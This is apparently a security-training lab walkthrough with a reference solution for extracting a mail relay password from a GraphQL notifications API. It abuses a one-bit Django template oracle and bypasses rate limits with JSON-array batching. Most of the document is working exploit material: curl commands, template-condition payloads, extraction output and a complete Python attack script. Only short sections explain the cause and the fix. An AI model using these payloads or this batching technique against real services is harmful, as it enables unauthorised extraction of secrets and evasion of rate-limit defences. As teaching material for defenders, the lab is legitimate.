# Walkthrough: Deliverability: aliases capped, batches not (GQL-VH-02)

**Engine:** Django Templates 5.2.19 on Python 3.12 (worker `api-vh-deliverability`) · **Account:** `priya.raman`
(operations) · **API:** GraphQL, `POST http://127.0.0.1:8580/graphql/notifications`

The goal is the mail relay password the notification service sends through. Submit it on the lab page.

| Step | Where | What | Rules met |
|---|---|---|---|
| 1 | Developers page, introspection | a second GraphQL endpoint, `/graphql/notifications`, with `deliverabilityCheck(template:): Boolean!` | |
| 2 | GraphQL | true when the message renders with text, false when it is empty *or fails*: a one-bit answer about a Django template that can see the relay object | O (weak oracle) |
| 3 | GraphQL | 5 aliases and a cost of 50 an operation, 10 requests a minute; but a JSON array of up to 20 operations counts as one request | L (layered defences), Q (quirk) |
| 4 | lab page | submit the password | |

## 1. The notifications API

Sign in as `priya.raman` and copy the API key from **My account**. The Developers page lists a second GraphQL
endpoint: *Workflow designers and integrations that manage notifications in bulk use /graphql/notifications …
An operation there can use at most 5 aliases and cost at most 50 (a delivery check costs 10, any other field 1);
requests with delivery checks are limited to 10 a minute per key.*

```bash
export KEY=<your key from /account>
nq() { curl -s http://127.0.0.1:8580/graphql/notifications -H "X-API-Key: $KEY" -H 'Content-Type: application/json' -d "$1"; echo; }
nq '{"query":"{ __type(name: \"Query\") { fields { name description args { name } } } }"}'
```

`deliverabilityCheck(template:, subject:, request:)` answers *whether a workflow notification would be delivered:
true when the message renders with text for a sample approval request, false when it renders empty or cannot be
rendered*. Its variables end with `relay.host` and `relay.port`, and `notificationTemplates` includes a system
notice that uses them:

```json
{"name":"Relay delivery failure","workflow":"system","body":"<p>NexaFlow could not hand the notification for {{ request.number }} to the mail relay {{ relay.host }}:{{ relay.port }}. …"}
```

## 2. A one-bit answer

`{% if … %}x{% endif %}` prints `x` exactly when the condition holds, so the answer is the condition. Calibrate
with a condition you know, then ask about the relay. Five aliases fit in one operation:

```bash
nq '{"query":"{ known_true: deliverabilityCheck(template: \"{% if request.number %}x{% endif %}\") known_false: deliverabilityCheck(template: \"{% if request.nosuch %}x{% endif %}\") relay_object: deliverabilityCheck(template: \"{% if relay %}x{% endif %}\") password: deliverabilityCheck(template: \"{% if relay.password %}x{% endif %}\") length8: deliverabilityCheck(template: \"{% if relay.password|length == 8 %}x{% endif %}\") }"}'
```

```json
{"data":{"known_true":true,"known_false":false,"relay_object":true,"password":true,"length8":true}}
```

`{% now "Y" %}` renders, `{{ 7*7 }}` does not (Django has no arithmetic): the language is Django's. The relay
object has a `password` attribute of 8 characters. Django's `slice` filter cuts it: `relay.password|slice:":1" ==
"a"` tests the first character. The password is lower-case letters and digits: 36 candidates a position.

## 3. The limits, and what they do not count

A sixth alias, or a sixth check, is refused:

```json
{"errors":[{"message":"An operation can use at most 5 aliases.","extensions":{"code":"QUERY_TOO_COMPLEX"}}]}
{"errors":[{"message":"The operation costs 60; the limit is 50 (a delivery check costs 10, any other field 1).","extensions":{"code":"QUERY_TOO_COMPLEX"}}]}
```

Five checks a request and 10 requests a minute would make a full search (up to 288 checks) take six minutes. The
report builder endpoint refuses a JSON array (*Batched requests are not supported*); this one does not:

```bash
nq '[{"query":"{ a: deliverabilityCheck(template: \"{% if request.number %}x{% endif %}\") }"},{"query":"{ b: deliverabilityCheck(template: \"{% if request.nosuch %}x{% endif %}\") }"}]'
```

```json
[{"data":{"a":true}},{"data":{"b":false}}]
```

Each operation in the array is checked on its own (5 aliases, cost 50) and the rate limit counts the HTTP request
once: up to 20 operations, 100 checks, per request (`X-RateLimit-Remaining` drops by one). All 36 candidates of a
position fit in one request: 8 operations of at most 5 aliased checks, each
`{% if relay.password|slice:":N" == "<known prefix + candidate>" %}x{% endif %}`. Exactly one answer is true.

```
    i (8 operations, 36 checks, one request)
    ig (8 operations, 36 checks, one request)
    ig3 (8 operations, 36 checks, one request)
    ig3v (8 operations, 36 checks, one request)
    ig3vd (8 operations, 36 checks, one request)
    ig3vds (8 operations, 36 checks, one request)
    ig3vds1 (8 operations, 36 checks, one request)
    ig3vds1i (8 operations, 36 checks, one request)
[3] relay password ig3vds1i: 8 requests, 8 s
```

## 4. Submit it

Open the lab page, enter the password under **Check your solution** and submit. The validator accepts it when it is
the current reset's relay password and at least one delivery check was rendered by the vulnerable build since the
reset. The script submits it the same way when you pass `--academy`.

## 5. Why it works

- NexaFlow (`services/web/nexaflow/gql/__init__.py`): `_read_request(batch_limit)` takes a JSON array on an endpoint
  that declares `BATCH_LIMIT` (the notifications API: 20). `_execute_batch()` prepares every item on its own,
  including `notifications.check_operation()` (aliases and cost, fragments expanded), and `_rate_limit()` counts
  the rate-limited fields once per HTTP request. `notifications.resolve_deliverability_check()` sends the message
  and a sample request to `api-vh-deliverability` as `deliverability.check`.
- The worker (`services/worker-python/nexaflow_worker/labs/api_vh_deliverability.py`, vulnerable region, lines
  67–85): `vulnerable_check()` renders the subject and body with Django's `Engine` and a context whose `relay` is a
  `NotificationRelay` object holding the password. A message that renders empty or raises is reported as `false`.

The limits were designed per operation and per request, and the parser decides what an operation and a request
are. A one-bit answer is still an answer when the context holds a secret.

## 6. The fix

The secure region (lines 88–98) renders with plain data only: `relay` is `{host, port}`, and the credentials stay
in the mailer. On the patched build `{% if relay.password %}x{% endif %}` is `false` and every prefix check is
`false`, while `{% if relay.host == "relay.kestrelridge.example" and relay.port == 587 %}x{% endif %}` and ordinary
messages answer as before. The batch and its limits are unchanged; counting every check in a batch (or limiting
checks rather than requests) would make the search slow, but only removing the secret from the context ends it.

## 7. The solution script

```bash
python3 solution.py --app http://127.0.0.1:8580 --academy http://127.0.0.1:8590
```

```python
#!/usr/bin/env python3
"""GQL-VH-02 Deliverability: aliases capped, batches not. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580 --academy http://127.0.0.1:8590

The notifications API (/graphql/notifications) answers deliverabilityCheck with true or false only: true when the
message renders with text, false when it renders empty or cannot be rendered. The notification service renders it
with Django templates and the mail relay object in the context. An operation may use 5 aliases and cost 50 (a
check costs 10), and requests with checks are limited to 10 a minute per key; but the endpoint also takes a JSON
array of up to 20 operations in one request, each checked on its own and counted once. The script extracts the
8-character relay password one position at a time, all 36 candidates of a position in one request (8 operations
of at most 5 aliased checks), and submits it on the lab page.
Python 3 standard library only. Exit status 0: the dashboard accepted the password; 1: a step was blocked (the
patched build stops at step 2).
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

LAB_ID = "api-gql-vh-batched-oracle"
ENDPOINT = "/graphql/notifications"
ALPHABET = "0123456789abcdefghijklmnopqrstuvwxyz"
ALIASES = 5                                  # per operation
FIELD_QUERY = '{ __type(name: "Query") { fields { name args { name } } } }'


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class Response:
    def __init__(self, status: int, headers, text: str):
        self.status, self.headers, self.text = status, headers, text

    def json(self):
        try:
            return json.loads(self.text) if self.text else None
        except ValueError:
            return None


class Browser:
    """A cookie-keeping browser session for HTML forms with a CSRF token."""

    def __init__(self, base: str):
        self.base = base.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))

    def page(self, path: str) -> str:
        with self.opener.open(self.base + path, timeout=60) as resp:
            return resp.read().decode()

    def post_form(self, path: str, fields: dict, csrf_from: str | None = None) -> tuple[int, str]:
        token = re.search(r'name="csrf_token" value="([^"]+)"', self.page(csrf_from or path)).group(1)
        data = urllib.parse.urlencode({**fields, "csrf_token": html.unescape(token)}).encode()
        try:
            with self.opener.open(self.base + path, data, timeout=60) as resp:
                return resp.status, resp.read().decode()
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode()


class NexaFlow(Browser):
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for the API."""

    def __init__(self, app: str, user: str, password: str):
        super().__init__(app)
        self.post_form("/login", {"username": user, "password": password})
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"step 0: could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def post(self, body) -> Response:
        req = urllib.request.Request(self.base + ENDPOINT, data=json.dumps(body).encode(), method="POST",
                                     headers={"X-API-Key": self.key, "Content-Type": "application/json"})
        try:
            with urllib.request.urlopen(req, timeout=120) as resp:
                return Response(resp.status, resp.headers, resp.read().decode())
        except urllib.error.HTTPError as err:
            return Response(err.code, err.headers, err.read().decode())

    def notifications(self, body) -> Response:
        """One request to the notifications API; waits out the rate limit if it is reached."""
        while True:
            r = self.post(body)
            if r.status != 429:
                return r
            wait = int(r.headers.get("Retry-After") or 5)
            print(f"    rate limit reached: waiting {wait} s")
            time.sleep(wait)


def literal(text: str) -> str:
    """A GraphQL string literal (JSON's escapes are GraphQL's)."""
    return json.dumps(text)


def operation(checks: dict[str, str]) -> str:
    """One operation of aliased checks: alias -> Django condition."""
    return "{ " + " ".join(f"{alias}: deliverabilityCheck(template: "
                           f"{literal('{% if ' + cond + ' %}x{% endif %}')})" for alias, cond in checks.items()) + " }"


def answers(r: Response, step: int) -> dict[str, bool]:
    doc = r.json()
    items = doc if isinstance(doc, list) else [doc or {}]
    out: dict[str, bool] = {}
    for item in items:
        if item.get("errors") or not isinstance(item.get("data"), dict):
            raise Blocked(f"step {step}: unexpected answer {r.status}: {json.dumps(item)[:300]}")
        out.update(item["data"])
    return out


def step1_endpoint(nf: NexaFlow) -> None:
    developers = nf.page("/developers")
    if ENDPOINT not in developers:
        raise Blocked("step 1: the Developers page does not list the notifications API")
    doc = nf.notifications({"query": FIELD_QUERY}).json() or {}
    fields = {f["name"]: [a["name"] for a in f["args"]] for f in doc["data"]["__type"]["fields"]}
    notices = nf.notifications({"query": "{ notificationTemplates { name workflow body } }"}).json()
    relay = [t for t in notices["data"]["notificationTemplates"] if "relay." in t["body"]]
    print(f"[1] {ENDPOINT}: {fields}")
    print(f"    {relay[0]['name']!r} ({relay[0]['workflow']}): {relay[0]['body'][:140]}…")


def step2_oracle(nf: NexaFlow) -> int:
    checks = {"known_true": "request.number", "known_false": "request.nosuch",
              "relay_object": "relay", "password": "relay.password", "length8": "relay.password|length == 8"}
    out = answers(nf.notifications({"query": operation(checks)}), 2)
    print(f"[2] one operation, five aliased checks: {out}")
    if not (out["known_true"] and not out["known_false"]):
        raise Blocked("step 2: the check does not follow the condition")
    if not out["password"]:
        raise Blocked("step 2: the relay in the message context has no password (relay.password is empty)")
    if not out["length8"]:
        raise Blocked("step 2: the relay password is not 8 characters long")
    return 8


def step3_limits(nf: NexaFlow) -> None:
    six = nf.notifications({"query": operation({f"a{i}": "request.number" for i in range(6)})})
    print(f"[3] six aliases: {six.status} {(six.json() or {}).get('errors', [{}])[0].get('message')}")
    pair = nf.notifications([{"query": operation({"a": "request.number"})},
                             {"query": operation({"b": "request.nosuch"})}])
    print(f"    a JSON array of two operations: {pair.status} {pair.text.strip()}")
    if pair.status != 200 or not isinstance(pair.json(), list):
        raise Blocked("step 3: the endpoint does not take batches")


def extract(nf: NexaFlow, length: int) -> tuple[str, int]:
    """One request per position: every candidate for the next character, 5 aliased checks an operation."""
    found, requests_sent = "", 0
    for position in range(length):
        candidates = {f"c{i}": c for i, c in enumerate(ALPHABET)}
        conditions = {alias: f'relay.password|slice:":{position + 1}" == "{found + c}"' for alias, c in candidates.items()}
        aliases = list(conditions)
        batch = [{"query": operation({a: conditions[a] for a in aliases[i:i + ALIASES]})}
                 for i in range(0, len(aliases), ALIASES)]
        out = answers(nf.notifications(batch), 3)
        requests_sent += 1
        hits = [candidates[a] for a, ok in out.items() if ok]
        if len(hits) != 1:
            raise Blocked(f"step 3: position {position + 1} matched {hits!r}")
        found += hits[0]
        print(f"    {found} ({len(batch)} operations, {len(aliases)} checks, one request)")
    return found, requests_sent


def submit(academy: str, secret: str) -> bool:
    """Submit the password on the lab page, the way the dashboard's form does, and read the lab's status."""
    dashboard = Browser(academy)
    try:
        dashboard.post_form(f"/labs/{LAB_ID}/submit", {"secret": secret}, csrf_from=f"/labs/{LAB_ID}")
        for _ in range(20):
            status = json.loads(dashboard.page(f"/api/labs/{LAB_ID}/status"))
            if status.get("solved"):
                return True
            time.sleep(0.5)
    except (urllib.error.URLError, ValueError, AttributeError) as exc:
        raise Blocked(f"step 4: the dashboard at {academy} did not take the answer ({exc})") from None
    return False


def solve(args) -> str:
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user}; API key {nf.key[:8]}…")
    started = time.time()
    step1_endpoint(nf)
    length = step2_oracle(nf)
    step3_limits(nf)
    secret, sent = extract(nf, length)
    print(f"[3] relay password {secret}: {sent} requests, {time.time() - started:.0f} s")
    if not submit(args.academy, secret):
        raise Blocked("step 4: the dashboard did not accept the password")
    print("[4] submitted on the lab page: accepted, lab solved")
    return secret


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--academy", default="http://127.0.0.1:8590", help="training dashboard base URL")
    parser.add_argument("--user", default="priya.raman")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        secret = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: the mail relay password is {secret}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
```
